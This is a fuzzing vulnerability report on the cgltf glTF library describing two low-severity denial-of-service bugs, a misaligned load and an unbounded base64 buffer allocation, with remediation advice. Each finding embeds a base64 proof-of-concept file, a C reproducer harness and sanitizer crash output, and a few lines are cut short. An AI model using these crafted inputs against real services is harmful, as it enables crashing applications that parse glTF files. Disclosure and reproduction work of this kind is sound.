# cgltf

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-188, CWE-789
**Upstream report**: [#306](https://github.com/jkuhlmann/cgltf/issues/306), [#307](https://github.com/jkuhlmann/cgltf/issues/307)
**Evidence type**: UBSAN, ASAN

---


## Finding 1: Misaligned type-punned dereference of accessor/bufferView data in cgltf (UBSAN misaligned-load reachable via official cgltf_validate / unpack APIs)

- **Severity**: low
- **CWE**: CWE-188
- **Sanitizer**: UndefinedBehaviorSanitizer (alignment; SIGILL under -fsanitize=undefined trap)
- **Location**: `cgltf.h:1553-1585 cgltf_calc_index_bound (callers cgltf.h:1632 sparse, cgltf.h:1719 primitive); cgltf.h:2224-2277 cgltf_component_read_integer / cgltf_component_read_float`

**Root cause.** When reading per-accessor component data, cgltf casts the pointer (buffer data base + accessor.byteOffset + bufferView.byteOffset) directly to uint16_t*/uint32_t*/float* and dereferences it (cgltf_calc_index_bound at cgltf.h:1571/1577, cgltf_component_read_integer at cgltf.h:2224-2226, cgltf_component_read_float at cgltf.h:2276). The code never checks whether that address is aligned for the access type, and cgltf_validate performs no alignment check either. The glTF spec requires byteOffset to be a multiple of the component size, but an attacker can craft a non-aligned byteOffset (e.g. 1), so the library performs a type-punned load from a misaligned address -- undefined behavior.

**Impact.** On UBSan/ASan builds (OSS-Fuzz/libFuzzer default configuration and this project's harness) a single crafted file deterministically aborts the official flow parse->load_buffers->validate (denial of service). On x86-64 misaligned loads are usually tolerated by the hardware, but the behavior is still undefined; on strict-alignment architectures such as ARM it can raise SIGBUS or return wrong data. No out-of-bounds memory access or code-execution evidence was found, so this is rated as a low-severity DoS / robustness defect.

**Remediation.** 1) Read every component through a memcpy byte-copy (e.g. uint16_t v; memcpy(&v, p, sizeof v);) to remove misaligned type punning; 2) add alignment validation to cgltf_validate per the glTF spec: accessor->offset, bufferView->offset and byteStride must be multiples of component_size, otherwise return cgltf_result_invalid_gltf; 3) make cgltf_calc_index_bound read via per-byte memcpy.

**Reproduction.**

- PoC file: `verify/poc_misaligned.glb (also afl_crashes_r3/id_r3_000000_sig04.bin family)`
- Exit code: `134`

```
cgltf.h:1571:19: runtime error: load of misaligned address 0x612000000165 for type 'unsigned short', which requires 2 byte alignment
0x612000000165: note: pointer points here
 49 4e 00 ab cd 00 00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  b9
             ^ 
    #0 ... in cgltf_calc_index_bound cgltf.h:1571:19
    #1 ... in cgltf_validate cgltf.h:1719:30
    #2 ... in main probe2.c:38 (parse->load_buffers->validate official flow)
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior cgltf.h:1571:19 in
Aborted (exit=134). Full AFL harness: SIGILL exit=132 (UBSan trap).
```

**Reproducer command.**

```bash
# 0) need the cgltf single header (this report targets cgltf v1.15, 2026-02-02 commit 85cd623).
#    choose one of:
#    wget -q https://raw.githubusercontent.com/jkuhlmann/cgltf/master/cgltf.h
#    or copy cgltf.h from your local cgltf source tree into the current directory.
# 1) rebuild the trigger input from the POC embedded in this report:
echo 'Z2xURgIAAAAsAQAACAEAAEpTT057ImFzc2V0Ijp7InZlcnNpb24iOiIyLjAifSwiYnVmZmVycyI6W3siYnl0ZUxlbmd0aCI6OH1dLCJidWZmZXJWaWV3cyI6W3siYnVmZmVyIjowLCJieXRlT2Zmc2V0IjoxLCJieXRlTGVuZ3RoIjo0fV0sImFjY2Vzc29ycyI6W3siYnVmZmVyVmlldyI6MCwiY29tcG9uZW50VHlwZSI6NTEyMywiY291bnQiOjEsInR5cGUiOiJTQ0FMQVIifV0sIm1lc2hlcyI6W3sicHJpbWl0aXZlcyI6W3siYXR0cmlidXRlcyI6eyJQT1NJVElPTiI6MH0sImluZGljZXMiOjB9XX1dfSAIAAAAQklOAKvNAAAAAAAA' | base64 -d > poc_misaligned.glb
# 2) compile the official-API reproducer (parse -> load_buffers -> validate, optional unpack):
cat > repro.c <<'EOF'
#define CGLTF_IMPLEMENTATION
#include "cgltf.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void* a(void* u, cgltf_size s){ (void)u; return malloc(s); }
static void  f(void* u, void* p){ (void)u; free(p); }

static void upf(const cgltf_accessor* acc){
    cgltf_size n = cgltf_accessor_unpack_floats(acc, NULL, 0);
    if(!n || n > (1u<<20)) return;
    cgltf_float* out = (cgltf_float*)malloc(n*sizeof(cgltf_float));
    if(!out) return;
    cgltf_accessor_unpack_floats(acc, out, n);
    free(out);
}
static void upi(const cgltf_accessor* acc){
    if(acc->type != cgltf_type_scalar) return;
    cgltf_component_type ct = acc->component_type;
    if(ct != cgltf_component_type_r_8u && ct != cgltf_component_type_r_16u && ct != cgltf_component_type_r_32u) return;
    cgltf_size count = acc->count;
    if(!count || count > (1u<<20)) return;
    cgltf_size ws[2] = { cgltf_component_size(ct), 4 };
    for(int i=0;i<2;i++){ void* out=malloc(count*ws[i]); if(!out) return;
        cgltf_accessor_unpack_indices(acc, out, ws[i], count); free(out); }
}

int main(int argc, char** argv){
    if(argc < 2) return 2;
    FILE* fp = fopen(argv[1], "rb"); if(!fp) return 3;
    fseek(fp,0,SEEK_END); long sz=ftell(fp); fseek(fp,0,SEEK_SET);
    unsigned char* buf=(unsigned char*)malloc(sz?sz:1);
    if(sz && fread(buf,1,sz,fp)!=(size_t)sz) return 3;
    fclose(fp);
    cgltf_options opt; memset(&opt,0,sizeof(opt));
    opt.memory.alloc_func=a; opt.memory.free_func=f;
    cgltf_data* data=NULL;
    cgltf_result r = cgltf_parse(&opt, buf, (cgltf_size)sz, &data);
    printf("parse=%d\n", r);
    if(r != cgltf_result_success){ free(buf); return 0; }
    cgltf_result lr = cgltf_load_buffers(&opt, data, NULL);
    printf("load_buffers=%d\n", lr);
    cgltf_result vr = cgltf_validate(data);
    printf("validate=%d\n", vr);
    if(argc > 2 && strcmp(argv[2],"unpack")==0){
        for(cgltf_size i=0;i<data->accessors_count;i++){ upf(&data->accessors[i]); upi(&data->accessors[i]); }
        printf("unpack done\n");
    }
    cgltf_free(data); free(buf);
    return 0;
}
EOF
clang -O1 -g -fsanitize=address,undefined -fno-sanitize-recover=all repro.c -o repro
# 3) reproduce (use the corresponding command for different POCs, see each trigger_path):
./repro poc_misaligned.glb
#   -> 
```

---

## Finding 2: cgltf_load_buffers data:base64 URI allocates output buffer using attacker-controlled buffer.byteLength (allocation-size-too-big / DoS)

- **Severity**: low
- **CWE**: CWE-789
- **Sanitizer**: AddressSanitizer (allocation-size-too-big)
- **Location**: `cgltf.h:1330 (cgltf_load_buffer_base64 allocation), reached from cgltf_load_buffers cgltf.h:1521 (data:...;base64 URI)`

**Root cause.** When cgltf_load_buffers meets a data:application/octet-stream;base64, URI (cgltf.h:1521), it passes the JSON-declared buffer.byteLength -- fully attacker-controlled -- straight to cgltf_load_buffer_base64 as the expected decoded size; that function's first action is to allocate an output buffer of exactly that size via memory_alloc (cgltf.h:1330). The library neither cross-checks byteLength against the actual base64 payload length (approx len*3/4) nor imposes any cap on the allocation. By setting byteLength to 2^64-1 (internally parsed/clamped to a ~0x7fffffffffffffff-byte request), a 125-byte glTF triggers a heap allocation request on the order of 2^63 bytes.

**Impact.** On default AddressSanitizer builds (this project's harness, OSS-Fuzz/libFuzzer default config) allocation-size-too-big aborts immediately, so a single unauthenticated tiny file can terminate the parsing process (DoS). Under a normal glibc allocator such an oversized malloc usually returns NULL and cgltf_load_buffer_base64 fails gracefully with cgltf_result_out_of_memory (=8; verified: with allocator_may_return_null=1 the run prints load_buffers=8 and exits 0), so real-world DoS impact is limited; however on overcommit-enabled allocators or memory-constrained embedded/server environments it may still reserve huge amounts of memory or trigger OOM. Rated low severity (resource-exhaustion/DoS vector); no OOB read/write or code execution.

**Remediation.** 1) In the data:base64 branch of cgltf_load_buffers, first estimate the maximum decoded size from the base64 payload length (len*3/4) and require it to be >= buffer.byteLength, or decode first and then verify the real length, instead of allocating on the declared value; 2) impose a sane upper bound on buffer.byteLength (e.g. 512 MiB) and reject over-limit buffers during parse/validate; 3) if allocation-by-size is kept, use overflow/cap-safe allocation and return out_of_memory consistently on failure.

**Reproduction.**

- PoC file: `verify/poc_b64_alloc.gltf`
- Exit code: `134`

```
=================================================================
==3844415==ERROR: AddressSanitizer: requested allocation size 0x7fffffffffffffff (0x8000000000001000 after adjustments for alignment, red zones etc.) exceeds maximum supported size of 0x10000000000 (thread T0)
    #0 0x... in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x... in cgltf_load_buffer_base64 /src/cgltf/cgltf.h:1330:40
    #2 0x... in cgltf_load_buffers /src/cgltf/cgltf.h:1521:24
    #3 0x... in LLVMFuzzerTestOneInput /work/harness.c:188:2
SUMMARY: AddressSanitizer: allocation-size-too-big /src/cgltf/cgltf.h:1330:40 in cgltf_load_buffer_base64
==3844415==ABORTING
(exit=134). Graceful path: ASAN_OPTIONS=allocator_may_return_null=1 -> parse=0 load_buffers=8(out_of_memory) validate=0 exit=0.
```

**Reproducer command.**

```bash
# 0) need the cgltf single header (this report targets cgltf v1.15, 2026-02-02 commit 85cd623).
#    choose one of:
#    wget -q https://raw.githubusercontent.com/jkuhlmann/cgltf/master/cgltf.h
#    or copy cgltf.h from your local cgltf source tree into the current directory.
# 1) rebuild the trigger input from the POC embedded in this report:
echo 'eyJhc3NldCI6eyJ2ZXJzaW9uIjoiMi4wIn0sImJ1ZmZlcnMiOlt7ImJ5dGVMZW5ndGgiOjE4NDQ2NzQ0MDczNzA5NTUxNjE1LCJ1cmkiOiJkYXRhOmFwcGxpY2F0aW9uL29jdGV0LXN0cmVhbTtiYXNlNjQsQUFBQSJ9XX0=' | base64 -d > poc_b64_alloc.gltf
# 2) compile the official-API reproducer (parse -> load_buffers -> validate, optional unpack):
cat > repro.c <<'EOF'
#define CGLTF_IMPLEMENTATION
#include "cgltf.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void* a(void* u, cgltf_size s){ (void)u; return malloc(s); }
static void  f(void* u, void* p){ (void)u; free(p); }

static void upf(const cgltf_accessor* acc){
    cgltf_size n = cgltf_accessor_unpack_floats(acc, NULL, 0);
    if(!n || n > (1u<<20)) return;
    cgltf_float* out = (cgltf_float*)malloc(n*sizeof(cgltf_float));
    if(!out) return;
    cgltf_accessor_unpack_floats(acc, out, n);
    free(out);
}
static void upi(const cgltf_accessor* acc){
    if(acc->type != cgltf_type_scalar) return;
    cgltf_component_type ct = acc->component_type;
    if(ct != cgltf_component_type_r_8u && ct != cgltf_component_type_r_16u && ct != cgltf_component_type_r_32u) return;
    cgltf_size count = acc->count;
    if(!count || count > (1u<<20)) return;
    cgltf_size ws[2] = { cgltf_component_size(ct), 4 };
    for(int i=0;i<2;i++){ void* out=malloc(count*ws[i]); if(!out) return;
        cgltf_accessor_unpack_indices(acc, out, ws[i], count); free(out); }
}

int main(int argc, char** argv){
    if(argc < 2) return 2;
    FILE* fp = fopen(argv[1], "rb"); if(!fp) return 3;
    fseek(fp,0,SEEK_END); long sz=ftell(fp); fseek(fp,0,SEEK_SET);
    unsigned char* buf=(unsigned char*)malloc(sz?sz:1);
    if(sz && fread(buf,1,sz,fp)!=(size_t)sz) return 3;
    fclose(fp);
    cgltf_options opt; memset(&opt,0,sizeof(opt));
    opt.memory.alloc_func=a; opt.memory.free_func=f;
    cgltf_data* data=NULL;
    cgltf_result r = cgltf_parse(&opt, buf, (cgltf_size)sz, &data);
    printf("parse=%d\n", r);
    if(r != cgltf_result_success){ free(buf); return 0; }
    cgltf_result lr = cgltf_load_buffers(&opt, data, NULL);
    printf("load_buffers=%d\n", lr);
    cgltf_result vr = cgltf_validate(data);
    printf("validate=%d\n", vr);
    if(argc > 2 && strcmp(argv[2],"unpack")==0){
        for(cgltf_size i=0;i<data->accessors_count;i++){ upf(&data->accessors[i]); upi(&data->accessors[i]); }
        printf("unpack done\n");
    }
    cgltf_free(data); free(buf);
    return 0;
}
EOF
clang -O1 -g -fsanitize=address,undefined -fno-sanitize-recover=all repro.c -o repro
# 3) reproduce (use the corresponding command for different POCs, see each trigger_path):
./repro poc_b64_alloc.gltf
#   -> expected: ASAN requested allocation size 0x7fffffffffffffff ... cgltf.h:1330 cgltf_load_buffer_base64 (exit 134)
# observe the graceful degradation of non-sanitizer behavior (malloc failure -> cgltf_result_out_of_memory=8):
ASAN_OPTIONS=allocator_may_return_null=1 ./repro poc_b64_a
```

---
